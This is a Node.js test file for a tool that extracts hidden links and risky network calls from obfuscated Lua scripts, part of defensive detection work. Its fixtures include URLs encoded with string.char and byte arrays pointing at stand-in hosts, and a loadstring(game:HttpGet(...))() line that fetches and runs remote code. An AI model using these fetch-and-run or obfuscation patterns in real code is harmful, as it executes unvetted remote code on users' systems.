'use strict';

const assert = require('node:assert');
const { execFileSync } = require('node:child_process');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { test } = require('node:test');

const { findLinks, renderLinks, bytesOf } = require('../src/polsec-links');

const SCRIPT = path.join(__dirname, '..', 'scripts', 'polsec-links.js');

test('a link written as text is found, and its host is not counted twice', () => {
  const result = findLinks('-- This file was obfuscated by Fulcrum [ https://polsec.net ]');
  assert.deepEqual(result.links.map(entry => `${entry.kind} ${entry.value}`), ['url https://polsec.net']);
  assert.equal(result.counts.url, 1);
  assert.equal(result.counts.host, 0);
});

test('a link the payload writes with string.char is found where it is written', () => {
  const source = 'local u = string.char(104,116,116,112,115,58,47,47,101,118,105,108,46,110,101,116,47,97,98,99)';
  const result = findLinks(source);
  assert.equal(result.links.length, 1);
  assert.equal(result.links[0].value, 'https://evil.net/abc');
  assert.match(result.links[0].origin, /^string\.char at line 1$/);
  assert.equal(result.arraysDecoded, 1);
});

test('a link hidden in a byte array is decoded, and one that is not bytes is left alone', () => {
  const hidden = findLinks('local t = {104,116,116,112,58,47,47,98,97,100,46,120,121,122,47,120}');
  assert.deepEqual(hidden.links.map(entry => entry.value), ['http://bad.xyz/x']);
  assert.match(hidden.links[0].origin, /^byte array at line 1$/);

  // A table of opcodes is not a string: 300 is not a byte.
  const opcodes = findLinks('local t = {300, 1, 2, 3, 4, 5, 6, 7, 8, 9}');
  assert.deepEqual(opcodes.links, []);
  assert.equal(opcodes.arraysDecoded, 0);
});

test('several links in one file all come back, with the line each one is on', () => {
  const source = [
    'local a = "https://one.example.com/v1"',
    'local b = "api.two.net/path"',
    'local c = "10.0.0.7:8080"',
    'local d = "/v2/verify"',
  ].join('\n');
  const result = findLinks(source);
  const lines = result.links.map(entry => `${entry.kind} ${entry.value} @${entry.line}`);
  assert.deepEqual(lines, [
    'url https://one.example.com/v1 @1',
    'host api.two.net/path @2',
    'ip 10.0.0.7:8080 @3',
    'endpoint /v2/verify @4',
  ]);
});

test('the calls that could send a link are reported with their name and line', () => {
  const source = 'local h = game:GetService("HttpService")\nlocal b = loadstring(game:HttpGet("https://x.dev/a"))()';
  const names = findLinks(source).calls.map(entry => `${entry.name}@${entry.line}`);
  assert.ok(names.includes('HttpGet@2'));
  assert.ok(names.includes('HttpService@1'));
  assert.ok(names.includes('loadstring@2'));
});

test('a file with no link says so instead of printing an empty list', () => {
  const result = findLinks('local a = 1\nlocal b = a + 2\n');
  assert.deepEqual(result.links, []);
  assert.deepEqual(renderLinks(result), ['-- links: none']);
});

test('the rendered list is capped and says how many were left out', () => {
  const source = Array.from({ length: 6 }, (_, index) => `"https://h${index}.example.com/x"`).join('\n');
  const rendered = renderLinks(findLinks(source), { limit: 2 });
  assert.equal(rendered.filter(line => line.startsWith('-- link: ')).length, 3);
  assert.match(rendered.join('\n'), /4 more not listed/);
});

test('bytesOf refuses a list that is not printable text', () => {
  assert.equal(bytesOf(['1', '2', '3', '4', '5', '6']), null);
  assert.equal(bytesOf(['104', '105']), null);
  assert.equal(bytesOf(['104', '105', '106', '107', '108', '109', '110']), 'hijklmn');
});

test('the command line writes the same list to a file', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'polsec-links-'));
  const input = path.join(dir, 'payload.lua');
  const output = path.join(dir, 'links.txt');
  fs.writeFileSync(input, 'local u = "https://polsec.net/loader"\n');
  const printed = execFileSync(process.execPath, [SCRIPT, input, '--out', output], { encoding: 'utf8' });
  assert.match(printed, /wrote .*1 link\(s\)/);
  assert.match(fs.readFileSync(output, 'utf8'), /-- link: url https:\/\/polsec\.net\/loader/);

  const json = execFileSync(process.execPath, [SCRIPT, input, '--json'], { encoding: 'utf8' });
  const parsed = JSON.parse(json);
  assert.equal(parsed.links[0].value, 'https://polsec.net/loader');
  fs.rmSync(dir, { recursive: true, force: true });
});
